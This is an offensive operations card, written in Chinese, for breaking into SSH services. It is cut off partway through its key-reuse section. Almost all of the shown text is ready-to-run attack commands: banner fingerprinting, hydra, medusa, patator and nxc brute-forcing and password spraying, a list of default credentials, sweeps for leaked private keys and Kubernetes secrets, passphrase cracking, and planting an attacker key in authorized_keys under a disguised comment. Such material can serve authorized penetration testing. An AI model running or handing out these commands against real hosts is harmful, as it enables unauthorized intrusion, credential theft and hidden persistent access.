# SSH-ATTACKS · SSH 攻击专项作战卡

**本卡定位**：SSH 是最常见的对外高价值入口——一条弱口令、一把复用私钥、一处宽松的 `AuthorizedKeysCommand`，落到 root 上的概率远高于 Web 漏洞链。
**覆盖**：46 个手法，按「发现指纹 → 口令 → 密钥 → 配置错误 → CVE → 跳板 → 持久化 → 日志侧」排布，每条给完整命令 + 前置 + 判据。
**用法**：命令在攻击机执行；`[TGT]`=目标、`[JUMP]`=已控跳板、`[INNER]`=内网主机、`[USER]`=用户名、`[KEY]`=私钥、`[ATTACKER]`=公网攻击机。入口不明的先跑 §一，读到认证方式再选 §二 或 §三。

| 项 | 值 |
|---|---|
| 卡 ID | SSH-ATTACKS |
| 域 / phase | `post-exp-ops/ssh-attack`，② 侦察 → ③ 边界突破 → ⑥ 横向 → ⑧ 持久化 → ⑨ 清场 |
| 上下游 | 上游 `recon/`、`identity-entry/IDENTITY-ATTACK-ENTRY.md`；下游 `credential-lateral/CREDENTIAL-LATERAL-MANUAL.md:1`、`persistence/PERSISTENCE-LINUX.md`、`anti-forensics/ANTI-FORENSICS-MANUAL.md` |
| 主工具 | `nmap` `masscan` `hydra` `medusa` `patator` `nxc` `ssh-mitm` `sshuttle` `hashcat` `john` |
## 一、发现与指纹
### 1. 端口发现与版本识别
```bash
nmap -p22 -sV -Pn --script ssh2-enum-algos,ssh-hostkey,ssh-auth-methods [TGT]
printf '' | timeout 5 nc -w3 [TGT] 22            # 原始 banner，绕过 -sV 指纹库
nmap -p22 -sV --script vulners [TGT]             # 版本→CVE 映射
```
```bash
# 变体 1：算法集 + 主机密钥 + 认证方法，一次拿三张表
nmap -p22 -sV -Pn -O --script ssh2-enum-algos,ssh-hostkey,ssh-auth-methods [TGT] -oA ssh-fp
# 变体 2：非标准端口 + 最大强度版本探测（脚本族只走 KEX，不需要账号）
nmap -p2222 -sV -Pn --version-all --script ssh2-enum-algos,ssh-hostkey [TGT]
# 变体 3：网段批量，先出资产表再逐个指纹
nmap -p22,222,2222,22022 -Pn --open -T4 --min-rate 1000 [CIDR] -oG ssh-open.gnmap
grep -E '22/open' ssh-open.gnmap | cut -d' ' -f2 > ssh-hosts.txt
# 变体 4：三个脚本输出全落盘，供 §27/§31 判版本
nmap -p22 -Pn --script ssh2-enum-algos,ssh-hostkey,ssh-auth-methods --script-args ssh2-enum-algos.kex_algs=true -oX ssh-fp.xml [TGT]
ssh-keyscan -t rsa,ecdsa,ed25519 -p 22 [TGT] 2>/dev/null | tee hostkeys.txt    # 只取 host key，不触发认证计数
ssh-audit -p 22 [TGT]                                                          # 算法审计，直出红黄绿
```
**前置**：TCP 22 可达，nmap ≥7.x 带 ssh 脚本族。｜**判据**：`22/tcp open ssh OpenSSH 8.9p1 Ubuntu-3ubuntu0.6` = 版本+发行版都拿到；`Supported authentication methods: publickey, password` = 密码认证开着，进 §二；只有 `publickey` → 走 §三。
### 2. banner 判断系统
| banner（`SSH-2.0-` 之后） | 系统 | 判读 |
|---|---|---|
| `OpenSSH_8.9p1 Ubuntu-3ubuntu0.6` | Ubuntu 22.04 | 第三段是补丁级别，`3ubuntu0.10` 起含 2024-6387 修复 |
| `OpenSSH_9.6p1 Ubuntu-3ubuntu13.5` | Ubuntu 24.04 | 9.x 基线 |
| `OpenSSH_8.4p1 Debian-5+deb11u3` | Debian 11 | `+deb11uN` = 安全更新计数 |
| `OpenSSH_9.2p1 Debian-2+deb12u3` | Debian 12 | — |
| `OpenSSH_8.0` / `7.4` / `8.7p1` | RHEL 8 / CentOS 7 / RHEL 9 | **无发行版后缀 = 红帽系**，7.4 弱 KEX 全开 |
| `dropbear_2020.81` | 嵌入式 / IoT / 路由器 | 认证面窄，口令优先 |
| `Cisco-1.25` | Cisco IOS 15 | `cisco/cisco` 常开 |
| `ROSSSH` | MikroTik RouterOS | `admin` 空口令常见 |
| `libssh_0.8.3` | libssh 服务端 | 直接对 §30 |

```bash
nmap -p22 -Pn --script banner --open -oG ssh-banners.gnmap [CIDR]
grep -oE 'SSH-2\.0-[^"\\]+' ssh-banners.gnmap | sort | uniq -c | sort -rn
```
```bash
# 原始 banner：不经过任何指纹库，最可信
timeout 5 bash -c 'exec 3<>/dev/tcp/[TGT]/22; head -c 128 <&3' | tr -d '\r'
printf 'SSH-2.0-probe\r\n' | timeout 5 nc -w3 [TGT] 22 | head -2
nmap -p22 -Pn -sV --version-all [TGT] | grep -E '^22/tcp'
# 网段批量抓 banner 落表
masscan -p22 [CIDR] --rate 5000 -oL b.txt
awk '!/^#/{print $4}' b.txt | sort -u | while read -r ip; do printf '%-16s ' "$ip"; timeout 3 bash -c "exec 3<>/dev/tcp/$ip/22; head -c 48 <&3" 2>/dev/null | tr -d '\r'; echo; done | tee banners.txt
# 11 型 banner → 分支 的一步判定
while IFS= read -r b; do case "$b" in
  *Ubuntu-*)  echo "$b -> Ubuntu 22.04/24.04：第三段补丁号 x.10+ 含 6387 修复 → §27" ;;
  *Debian-*)  echo "$b -> Debian 11/12：+debXXuN 是安全更新计数 → §27" ;;
  *dropbear*) echo "$b -> 嵌入式/IoT：认证面窄，口令优先 → §7" ;;
  *Cisco-*)   echo "$b -> IOS 15：cisco/cisco 常开 → §11" ;;
  *ROSSSH*)   echo "$b -> RouterOS：admin 空口令 → §11" ;;
  *libssh*)   echo "$b -> libssh 服务端：直接 §30 认证绕过" ;;
  OpenSSH_*)  echo "$b -> 无发行版后缀=红帽系/自编译：弱 KEX 全开 → §31" ;;
  *)          echo "$b -> 抹除或定制：按算法集回 §1" ;;
esac; done < banners.txt
```
**前置**：无。｜**判据**：无后缀 = 自编译或厂商抹除（红帽系、定制镜像占多数）；带 `Ubuntu-`/`Debian-` 可直接对标补丁日；`libssh`/`dropbear`/设备厂牌各走独立分支，OpenSSH 的 PoC 套不过去。
### 3. 认证方式解读
```bash
ssh -o PreferredAuthentications=keyboard-interactive,password \
    -o PubkeyAuthentication=no -o StrictHostKeyChecking=no [USER]@[TGT]
```
| 输出 | 含义 | 下一步 |
|---|---|---|
| `publickey` | 只认密钥 | §三 找 key，或 §29 先枚举用户名 |
| `publickey, password` | 双开 | §二 优先，成功率最高 |
| `publickey, keyboard-interactive` | PAM 后端，等同密码 | 用 `PreferredAuthentications=keyboard-interactive` 再爆 |
| `gssapi-with-mic` | Kerberos / AD 集成 | `ssh -o GSSAPIAuthentication=yes [USER]@[TGT]`；机器在域内，转 `ad-chain/` |
| `hostbased` | 主机信任 `shosts.equiv`/`~/.shosts` | 找可写点，写自己主机名 |

```bash
# 探 1：不给任何方法，只看服务端方法集（合法与非法用户都回）
ssh -o PreferredAuthentications=none -o StrictHostKeyChecking=no [USER]@[TGT] 2>&1 | grep -E 'Permission denied|Authentication methods'
# 探 2：逐方法试探（keyboard-interactive 常被漏，等同密码通道）
ssh -o PreferredAuthentications=keyboard-interactive -o PubkeyAuthentication=no [USER]@[TGT]
ssh -o PreferredAuthentications=hostbased -o PubkeyAuthentication=no [USER]@[TGT]
ssh -o PreferredAuthentications=gssapi-with-mic -o PubkeyAuthentication=no [USER]@[TGT]
# 探 3：-v 逐行解读（KEXINIT 给算法集，后两行给认证分支）
ssh -v -o PreferredAuthentications=none -o PubkeyAuthentication=no [USER]@[TGT] 2>&1 | grep -E 'remote software version|kex: algorithm|peer server KEXINIT|Authentications that can continue|Next authentication method|Permission denied'
# 探 4：四种方法集一次打成表，批量资产用
for m in none publickey,password keyboard-interactive gssapi-with-mic hostbased; do printf '%-26s ' "$m"; ssh -o PreferredAuthentications="$m" -o PubkeyAuthentication=no -o BatchMode=yes -o ConnectTimeout=4 [USER]@[TGT] 2>&1 | tail -1; done
```
**前置**：任一用户名（非法用户同样回方法列表）。｜**判据**：末尾括号即服务端启用方法集；`Password:` 提示出现 = PAM 密码通道可走。
### 4. 是否允许密码认证（`PasswordAuthentication`）
```bash
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password \
    -o NumberOfPasswordPrompts=1 [USER]@[TGT]
sshd -T | grep -iE 'passwordauthentication|permitrootlogin|maxauthtries|permitempty'
sshd -T -C user=root,host=[TGT],addr=[ATTACKER] | grep -i passwordauth   # 展开 Match 分支
grep -riE '^(PasswordAuthentication|PermitRootLogin|MaxAuthTries)' /etc/ssh/sshd_config*
```
```bash
# 变体 1：非交互验证密码通道（回 uid=0 即「开着且口令对」）
sshpass -p '[PASS]' ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password -o StrictHostKeyChecking=no -o NumberOfPasswordPrompts=1 [USER]@[TGT] 'id'
# 变体 2：空口令通道（PermitEmptyPasswords yes 时直接进）
sshpass -p '' ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 [USER]@[TGT] 'id'
# 变体 3：只看 Password: 提示是否出现，不提交口令
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 [USER]@[TGT] </dev/null 2>&1 | grep -iE 'password:|Permission denied'
# 落地后：只读生效值，含 drop-in 与 Match 覆盖
sshd -T | grep -E '^(passwordauthentication|permitemptypasswords|permitrootlogin|maxauthtries|usepam|kbdinteractiveauthentication)'
sshd -T -C user=[USER],host=[TGT],addr=[ATTACKER] | grep -E '^(passwordauthentication|permitrootlogin)'
grep -rHE '^\s*(PasswordAuthentication|PermitEmptyPasswords)' /etc/ssh/sshd_config /etc/ssh/sshd_config.d/*.conf 2>/dev/null
awk 'tolower($1)=="match"{m=NR} m && /PasswordAuthentication/{print FILENAME":"NR": "$0}' /etc/ssh/sshd_config
```
**前置**：一个用户名，探测会留一条 `Failed password`。｜**判据**：`Permission denied (publickey).` = 密码关（走 §三）；带 `,password` = 开；`sshd -T` 回 `passwordauthentication yes` 即确认——`-C` 才能读到 `Match User/Address` 里的真实值，`grep sshd_config` 读的是字面值。
### 5. 非标准端口与跳板端口
```bash
sudo masscan -p22,222,2222,2200,2022,8022,10022 --rate 5000 -oL ssh-alt.txt [CIDR]
sudo masscan -p1-65535 --rate 20000 -oL all-open.txt [CIDR]
grep -E ' (22|222|2222|2200|2022|8022|10022) ' all-open.txt
nmap -sV -Pn --script banner -iL candidates.txt -oA confirm      # masscan 不认 banner，回扫确认
nmap -Pn -p32768-60999 --open --min-rate 3000 [CIDR] -oG docker.gnmap   # docker -p 动态段
```
```bash
# 变体 1：nmap 静态端口表，快且噪声低于 masscan
nmap -Pn -n -p22,222,2222,2200,2022,8022,10022,22022,20222 --open -T4 [CIDR] -oG alt.gnmap
# 变体 2：masscan 全端口 → 只对回调端口做 banner，出现 SSH-2.0 才算确认
sudo masscan -p1-65535 --rate 10000 -oL all.txt [CIDR]
awk '!/^#/{print $4, $3}' all.txt | while read -r ip port; do printf '%-16s %-6s ' "$ip" "$port"; timeout 3 bash -c "exec 3<>/dev/tcp/$ip/$port; head -c 40 <&3" 2>/dev/null | tr -d '\r'; echo; done | grep 'SSH-2.0' | tee ssh-confirmed.txt
# 变体 3：K8s NodePort 与 docker 映射段（横向最值钱的两段）
nmap -Pn -p30000-32767 --open --min-rate 2000 [CIDR] -oG k8s.gnmap ; grep -i ssh k8s.gnmap
sudo masscan -p32768-60999 --rate 20000 [CIDR] -oL docker.txt ; grep -c 'open' docker.txt
# 变体 4：已知存活主机上只扫跳板常用端口
nmap -Pn -sV --version-light -p2222,2200,8022 -iL hosts.txt -oA alt-confirm
```
**前置**：`sudo`（raw socket），`--rate` 按出口带宽给。｜**判据**：masscan 命中 = 端口回了 SYN-ACK，不等于 SSH；确认靠 banner 出现 `SSH-2.0-`。跳板常改到 `2222/2200/8022`，K8s NodePort 在 `30000-32767`，docker 映射在 `32768-60999`——这三段是内网横向最值钱的扫描区。
## 二、密码攻击
### 6. 先查锁定策略（`MaxAuthTries` / fail2ban）
```bash
for i in 1 2 3 4 5 6; do timeout 5 ssh -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 \
  -o StrictHostKeyChecking=no baduser@[TGT] 2>&1 | tail -1; sleep 2; done
time ssh -o ConnectTimeout=4 [USER]@[TGT] true                   # ban 后立刻验证形态
sshd -T | grep -iE 'maxauthtries|logingracetime|maxstartups'
grep -rE '^(maxretry|findtime|bantime|ignoreip)' /etc/fail2ban/jail.local /etc/fail2ban/jail.d/
fail2ban-client status sshd
```
```bash
# 变体：逐个递增连接，精确定位断点（第 N 次被秒断 = MaxAuthTries/N 或 ban 阈值）
for i in $(seq 1 10); do printf '%2d ' "$i"; timeout 6 ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o StrictHostKeyChecking=no baduser@[TGT] 2>&1 | tail -1; sleep 1; done
# 变体：fail2ban 阈值与当前封禁表（落地后才有）
fail2ban-client get sshd maxretry ; fail2ban-client get sshd findtime ; fail2ban-client status sshd
# 变体：换一个出口 IP 复核（自己被 ban 时，时间差会直接说话）
/usr/bin/time -f 'connect %e s' ssh -o ConnectTimeout=4 -o PreferredAuthentications=password [USER]@[TGT] true 2>&1 | tail -2
# 变体：sshd 侧的三道限速参数
sshd -T | grep -iE 'maxauthtries|maxsessions|maxstartups|logingracetime|permitrootlogin|denyusers'
```
**前置**：一个可试用户名（无效用户同样计数）。｜**判据**：第 4–6 次出现 `Connection closed by [TGT] port 22`（秒断，不是 `Permission denied`）= 有连接级封禁；一直回 `Permission denied` = 无 ban，`hydra -t 4` 可放开跑。`MaxAuthTries` 默认 6，是 `-t` 之外的第二道限速。
### 7. `hydra` 完整命令
```bash
hydra -L users.txt -P pass.txt -t 4 -f -V -o hydra-ssh.txt ssh://[TGT]:22
hydra -l root -P pass.txt -t 4 -f -e nsr ssh://[TGT]              # 附空口令/用户名当口令/反写
hydra -L users.txt -p 'Spring2024!' -t 4 -f ssh://[TGT]           # 密码喷洒
hydra -M hosts.txt -L users.txt -P pass.txt -t 4 -f -I ssh        # 多目标，-I 忽略恢复文件
```
```bash
# 全参数版：-L/-P 字典、-t 并发、-f 命中即停、-V 逐条回显、-o 落盘、-I 忽略恢复文件
hydra -L users.txt -P pass.txt -t 4 -f -V -o hydra-ssh.txt -I ssh://[TGT]:22
# 三连探测 + 非标端口 + 超时：-e nsr（空口令/用户名当口令/反写）、-s 端口、-w 秒
hydra -l root -P pass.txt -t 4 -f -e nsr -s 2222 -w 15 -o hydra-root.txt ssh://[TGT]
# 密码喷洒：一个口令打全表用户，避开单账号 MaxAuthTries 计数
hydra -L users.txt -p '[PASS]' -t 4 -f -o spray.txt ssh://[TGT]
# 多目标 + 断点续跑（中断后用 -R，别用 -I 从头再来）
hydra -M hosts.txt -L users.txt -P pass.txt -t 4 -f -o multi.txt -R ssh
# 低噪音：单线程 + 每次硬等，配合 §46 算时间预算
hydra -l root -P pass.txt -t 1 -W 150 -f -o slow.txt ssh://[TGT]
# 只看命中不刷屏
hydra -L users.txt -P pass.txt -t 4 -f -q ssh://[TGT] | tee hits.txt
```
**前置**：§3 确认 `password` 在列表；SSH 模块 `-t` 上限 4，超过会被 `MaxStartups` 丢连接。｜**判据**：命中行 `[22][ssh] host: [TGT]   login: root   password: toor`；`-o` 文件末行 `1 valid password found`。全量零命中且无 ban = 字典问题，换 §11。
### 8. `medusa` / `patator` 对比
```bash
medusa -h [TGT] -n 22 -U users.txt -P pass.txt -M ssh -t 4 -f -e nsr -O medusa.log
patator ssh_login host=[TGT] port=22 user=FILE0 password=FILE1 0=users.txt 1=pass.txt \
  -x ignore:mesg='Authentication failed.' --rate-limit=0.5 -l /tmp/pat.log
```
| 维度 | hydra | medusa | patator |
|---|---|---|---|
| 并发 | 每目标一进程，信号量控速 | 线程池，`-t` 全局 | 单进程 epoll，`--rate-limit` 精确到秒 |
| 续跑 | `-R` 原生恢复 | 无内置，靠 `-O` 日志比对 | `-l` + `--max-retry` |
| 失败判定 | 模块正则 | 模块正则 | `-x ignore:` 自定义响应串 |
| 低噪音 | `-t 1 -W 180` 硬等 | `-t 1 -r` 重试间隔 | `--rate-limit=0.006`（≈1 次/167s） |

```bash
# medusa 全参数：-M ssh 模块、-t 线程、-f 命中即停、-e nsr、-O 日志、-r 重试间隔、-v 6 全量
medusa -h [TGT] -n 22 -U users.txt -P pass.txt -M ssh -t 4 -f -e nsr -O medusa.log -r 3
medusa -H hosts.txt -U users.txt -P pass.txt -M ssh -t 4 -f -O medusa-multi.log              # 多目标
medusa -h [TGT] -n 2222 -u root -P pass.txt -M ssh -t 1 -f -v 6 -O medusa-v.log              # 非标端口 + 全量回显
# patator 全参数：0=/1= 绑文件、-x ignore 自定义失败串、--rate-limit 精确节流、-l 会话日志
patator ssh_login host=[TGT] port=22 user=FILE0 password=FILE1 0=users.txt 1=pass.txt \
  -x ignore:mesg='Authentication failed.' -x ignore:code=255 --rate-limit=0.5 -t 4 --timeout=20 -l /tmp/pat.log
patator ssh_login host=[TGT] user=root password=FILE0 0=pass.txt -x ignore:mesg='Permission denied' --rate-limit=0.006
patator ssh_login host=FILE0 user=[USER] password='[PASS]' 0=hosts.txt -x ignore:mesg='Authentication failed.'    # 喷洒
# 先手动抓一条真实失败串，-x ignore 别照抄英文
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 baduser@[TGT] 2>&1 | tail -1
```
**前置**：`-x ignore` 的串要与目标真实失败语一致（本地化版本会变，先手动 `ssh` 抓一条）。｜**判据**：medusa 回 `ACCOUNT FOUND: [ssh] Host: [TGT] User: root Password: toor`；patator 命中行 `ssh_login - 0 | 1 | root | toor | ...` 且失败串不再刷屏。
### 9. `nxc ssh` 批量模式
```bash
nxc ssh 10.10.10.0/24 -u users.txt -p pass.txt --continue-on-success -t 10
nxc ssh [TGT] -u users.txt -p pass.txt --no-bruteforce          # 同行配对，不笛卡尔积
nxc ssh [TGT] -u root -p toor -x 'id; hostname; sudo -n -l'     # nxc ≥1.2 支持 -x
nxc ssh [TGT] --port 2222 -u root -p toor
nxc ssh [TGT] -u root --key-file [KEY]                          # 参数名以 nxc ssh -h 为准
```
```bash
nxc ssh [TGT] -u users.txt -p pass.txt --continue-on-success -t 10 --timeout 10 -v
nxc ssh [TGT] -u users.txt -p pass.txt --no-bruteforce -x 'id; hostname; uname -a'      # 同行配对 + 直接执行
nxc ssh 10.10.10.0/24 -u users.txt --key-file [KEY] --continue-on-success -t 10         # 网段铺 key
nxc ssh [TGT] -u root -p '[PASS]' --port 2222 -x 'sudo -n -l; cat /etc/os-release | head -2'
nxc ssh [TGT] -u root -p '[PASS]' --generate-host-file ssh-hosts.txt                    # 命中主机落成清单，喂 §15
nxc ssh -h | grep -E 'key-file|no-bruteforce|port'                                      # 参数名以本机版本为准
```
**前置**：`pipx install netexec`。｜**判据**：`[+] SSH 10.10.10.5 22 [TGT] root:toor` 为成功；`-x` 有回显 = 拿到非交互执行，直接进 §六。
### 10. 用户名的来源
```bash
trufflehog github --org=[ORG] --only-verified ; gitleaks detect --source repo/ -v
grep -rInE '(ssh|scp|sftp|rsync)[^|]*[a-zA-Z0-9._-]+@' repo/ | grep -oE '[a-zA-Z0-9._-]+@' | tr -d @ | sort -u
curl -s 'http://[TGT]/index.php?p=../../../../etc/passwd' | awk -F: '$3>=1000 && $3<65534 {print $1}'
nxc smb [DC] -u '' -p '' --users ; nxc ldap [DC] -u [USER] -p pass --users
kerbrute userenum -d [DOM] --dc [DC] users.txt -t 50            # 不打 4625
smtp-user-enum -M VRFY -U users.txt -t [TGT]
cut -d' ' -f1 ~/.ssh/known_hosts | tr ',' '\n' | sort -u
grep -hoE '(ssh|scp) +[a-zA-Z0-9._-]+@' ~/.bash_history | awk '{print $2}' | cut -d@ -f1 | sort -u
```
**前置**：任一把字符串带出来的读点。｜**判据**：`$3>=1000` 是真人；`/usr/sbin/nologin`、`/bin/false` 的账号同样是有效 SSH 用户名（交互 shell 拿不到，`command=` 型 forced command 与公钥认证能过）。镜像默认账号必带 `ubuntu` `debian` `centos` `ec2-user` `vagrant` `admin` `pi`。
### 11. 20 条高命中弱口令组合
| # | 组合 | 命中面 | # | 组合 | 命中面 |
|---|---|---|---|---|---|
| 1 | `root:root` | 老设备、容器镜像 | 11 | `admin:admin` | 路由器、NAS |
| 2 | `root:toor` | Kali 系镜像 | 12 | `root:cisco` | 网络设备 |
| 3 | `root:123456` | 国内 IDC、托管机 | 13 | `admin:(空)` | 打印机、MikroTik |
| 4 | `root:password` | 云主机模板 | 14 | `test:test` | 测试机、CI runner |
| 5 | `root:P@ssw0rd` | 交接只改一半 | 15 | `git:git` | 自建 GitLab/Gitea |
| 6 | `ubuntu:ubuntu` | 官方 Ubuntu 镜像 | 16 | `docker:docker` | 运维模板机 |
| 7 | `debian:debian` | Debian 云镜像 | 17 | `ansible:ansible` | 自动化中控机 |
| 8 | `centos:centos` | CentOS 6/7 镜像 | 18 | `oracle:oracle` | 数据库一体机 |
| 9 | `vagrant:vagrant` | 开发机、Vagrant box | 19 | `postgres:postgres` | 老部署 |
| 10 | `pi:raspberry` | 树莓派、IoT 网关 | 20 | `[USER]:[HOSTNAME]` / `[USER]2024!` | 按命名规范生成的「规范口令」 |

```bash
for u in $(cat users.txt); do echo "$u"; echo "${u}2024!"; echo "${u}@123"; echo "${u}123"; echo "${u^}@$(date +%Y)"; done > pass-gen.txt
sed -i "s/\[HOSTNAME\]/$HOST/" pass-gen.txt
```
```bash
# 20 条组合落成 user:pass 对，按 --no-bruteforce 同行打，不做笛卡尔积
cat > combo.txt <<'EOF'
root:root
root:toor
root:123456
root:password
root:P@ssw0rd
ubuntu:ubuntu
debian:debian
centos:centos
vagrant:vagrant
pi:raspberry
admin:admin
root:cisco
test:test
git:git
docker:docker
ansible:ansible
oracle:oracle
postgres:postgres
EOF
awk -F: '{print $1}' combo.txt | sort -u > u20.txt ; awk -F: '{print $2}' combo.txt | sort -u > p20.txt
hydra -C combo.txt -t 4 -f -V -o combo-hit.txt ssh://[TGT]:22          # hydra 直接吃 user:pass 文件
nxc ssh [TGT] -u u20.txt -p p20.txt --no-bruteforce --continue-on-success
# 第 20 类：按命名规范生成口令（[HOSTNAME] 换成真实主机名）
HOST=[HOSTNAME] ; for u in $(cat u20.txt); do printf '%s\n%s2024!\n%s@123\n%s123\n%s@%s\n' "$u" "$u" "$u" "$u" "$u" "$(date +%Y)"; done | sort -u > pass-gen.txt
medusa -h [TGT] -n 22 -U u20.txt -P pass-gen.txt -M ssh -t 4 -f -O medusa-20.log
```
**前置**：主机名（banner、`nmap -sV`、web 页脚、证书 CN）。｜**判据**：第 20 类在托管 IDC 与政企内网命中率最高；同一口令跨 5 台以上复用是常态，命中一次直接接 §15 铺网段。
## 三、密钥攻击
### 12. 私钥泄露的常见位置
```bash
sudo find / -xdev \( -name 'id_rsa' -o -name 'id_ed25519' -o -name 'id_ecdsa' -o -name '*.pem' -o -name '*.ppk' \) -type f 2>/dev/null
sudo grep -rIl --exclude-dir={proc,sys,dev,run} -e 'BEGIN OPENSSH PRIVATE KEY' -e 'BEGIN RSA PRIVATE KEY' / 2>/dev/null
ls -la /root/.ssh /home/*/.ssh ; cat /root/.ssh/config /home/*/.ssh/config 2>/dev/null
git log --all --full-history --diff-filter=A -- '**/id_rsa' '**/*.pem' '*.ppk' ; docker save [IMAGE] -o /tmp/i.tar && mkdir -p /tmp/layer && tar -xf /tmp/i.tar -C /tmp/layer && grep -rIl 'PRIVATE KEY' /tmp/layer/
tr '\0' '\n' < /proc/*/environ 2>/dev/null | grep -iE 'SSH_|PRIVATE_KEY|DEPLOY_KEY'
```
```bash
# 变体 1：按文件名 + 按内容双路找，别只找 id_rsa
sudo find / -xdev -type f \( -name '*_rsa*' -o -name '*_ed25519*' -o -name '*.pem' -o -name '*.key' -o -name '*.ppk' -o -name '*.p12' -o -name '*.jks' \) 2>/dev/null | tee keyfiles.txt
sudo grep -rIl --binary-files=text -e 'BEGIN OPENSSH PRIVATE KEY' -e 'BEGIN RSA PRIVATE KEY' -e 'BEGIN EC PRIVATE KEY' -e 'BEGIN DSA PRIVATE KEY' / 2>/dev/null | tee -a keyfiles.txt
# 变体 2：编排/CI 面（环境变量、k8s secret、容器层）
cat /proc/1/environ /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -iE 'SSH_PRIVATE|DEPLOY_KEY|GIT_SSH|PRIVATE_KEY'
kubectl get secret -A -o json 2>/dev/null | grep -oE '"ssh-privatekey": "[^"]+"' | head
docker save [IMAGE] -o /tmp/i.tar && mkdir -p /tmp/layer && tar -xf /tmp/i.tar -C /tmp/layer && grep -rIl 'PRIVATE KEY' /tmp/layer/ | head
# 变体 3：历史与备份包
git log --all --full-history --diff-filter=A --name-only --pretty=format: | grep -iE 'id_rsa|\.pem$|\.ppk$' | sort -u
find / -xdev \( -name '*.tar*' -o -name '*.zip' -o -name '*.tgz' \) 2>/dev/null | head -50 | xargs -I{} sh -c 'tar -tf "{}" 2>/dev/null | grep -qiE "id_rsa|\.pem$" && echo "  in {}"'
# 可用性 + 指纹一次出（能打印指纹 = 文件完整）
for f in $(sort -u keyfiles.txt); do ssh-keygen -lf "$f" 2>/dev/null && echo "  -> $f"; done | paste - - | tee keyfps.txt
```
**前置**：任一读权限（LFI、备份目录、可 clone 的 Git 仓库、可 pull 的镜像）。｜**判据**：`-----BEGIN OPENSSH PRIVATE KEY-----` 或 `-----BEGIN RSA PRIVATE KEY-----` 即私钥；`ssh-keygen -lf [KEY]` 能打印指纹 = 文件完整可用（报 `invalid format` = 截断或加密头缺失）。
### 13. 从私钥到登录
```bash
chmod 600 [KEY] && ssh-keygen -lf [KEY]
ssh -i [KEY] -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null [USER]@[TGT]
for u in root ubuntu debian centos ec2-user admin git; do ssh -i [KEY] -o IdentitiesOnly=yes -o BatchMode=yes -o ConnectTimeout=4 -o StrictHostKeyChecking=no $u@[TGT] 'id' 2>/dev/null && echo "[+] $u"; done
ssh-keygen -p -m PEM -f [KEY]          # 老工具链只认 PEM
```
```bash
# 先判有没有口令，再决定走 §14 还是直登
ssh-keygen -y -f [KEY] -P '' >/dev/null 2>&1 && echo 'no passphrase' || echo 'passphrase set -> §14'
# 格式/权限/换行 三连修（Windows 拷来的 key 常带 CRLF 或 644）
chmod 600 [KEY] ; sed -i 's/\r$//' [KEY] ; ssh-keygen -p -m PEM -N '' -P '' -f [KEY] 2>/dev/null
# 单用户直登 + 交互 shell + 顺手看 sudo
ssh -i [KEY] -o IdentitiesOnly=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -t [USER]@[TGT] 'id; hostname; sudo -n -l'
# 用户名轮询（镜像默认账号优先）
for u in root ubuntu debian centos ec2-user admin git docker ansible deploy; do ssh -i [KEY] -o IdentitiesOnly=yes -o BatchMode=yes -o ConnectTimeout=4 -o StrictHostKeyChecking=no "$u"@[TGT] 'id' 2>/dev/null && echo "[+] $u"; done
# 非标端口 + 跳板
ssh -i [KEY] -p 2222 -J [USER]@[JUMP] [USER]@[TGT] 'id'
# 只验 key 不通 shell（更快，权限/属主问题也能暴露）
ssh -i [KEY] -o IdentitiesOnly=yes -o BatchMode=yes -o ConnectTimeout=4 [USER]@[TGT] true && echo KEY_OK
```
**前置**：私钥 + 目标 `authorized_keys` 挂着对应公钥；`~/.ssh` 700、私钥 600。｜**判据**：回 `uid=0(root)` = 直接 root；`Permission denied (publickey)` = 这把 key 不在此机授权列表（转 §15）；`bad permissions` = 只差 chmod；`incorrect passphrase` = 转 §14。
### 14. 带 passphrase 的私钥
```bash
python3 /usr/share/john/ssh2john.py [KEY] > key.hash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash ; john --show key.hash
hashcat -m 22931 key.hash rockyou.txt -O -w 3
hashcat -m 22931 key.hash -a 0 -r /usr/share/hashcat/rules/best64.rule rockyou.txt
ssh-keygen -p -f [KEY] -P 'oldpass' -N ''        # 已有口令时直接剔掉
```
| hash 头 | hashcat 模式 |
|---|---|
| `$1$` / `$6$`（OpenSSH 新格式） | `22931` |
| `$3$` / `$4$`（旧 PEM 3DES / AES-128） | `22951` / `22941` |
| `$0$`（RSA PEM 未封装） | `22911` |

```bash
# 先统一格式：老 PEM 与新 OpenSSH 头的 hashcat 模式不同
head -1 [KEY] ; ssh-keygen -p -m PEM -P '' -N '' -f [KEY] 2>/dev/null ; head -1 [KEY]
# john：字典 + 规则，命中率最高
ssh2john [KEY] > key.hash ; john --wordlist=/usr/share/wordlists/rockyou.txt --rules=best64 key.hash ; john --show key.hash
# hashcat：字典 + best64 规则，30 秒刷一次状态
hashcat -m 22931 key.hash /usr/share/wordlists/rockyou.txt -O -w 3 -r /usr/share/hashcat/rules/best64.rule --status --status-timer 30
# hashcat：掩码兜底（公司命名规范口令）
hashcat -m 22931 key.hash -a 3 '?u?l?l?l?l?d?d?s' -i --increment-min 6
# 已有口令时直接剔掉 passphrase
ssh-keygen -p -f [KEY] -P '[OLDPASS]' -N ''
# 口令啃不动就换 key（§38/§39），别死在这
ssh-keygen -t ed25519 -f ./newkey -N '' -C "ops@backup" && ssh -i ./newkey [USER]@[TGT] 'mkdir -p ~/.ssh && chmod 700 ~/.ssh && cat >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys' < ./newkey.pub
```
**前置**：加密私钥本体；模式必须与 `ssh2john` 的 `$N$` 前缀对上，否则 `Token length exception`。｜**判据**：`john --show` 回 `key:passphrase`；hashcat 回 `Status: Cracked` + `Recovered`。
### 15. 密钥复用（一把 key 试全网）
```bash
for k in keys/*; do chmod 600 "$k"; for h in $(cat hosts.txt); do
  for u in root ubuntu debian centos ec2-user admin; do
    out=$(ssh -i "$k" -o IdentitiesOnly=yes -o BatchMode=yes -o ConnectTimeout=4 \
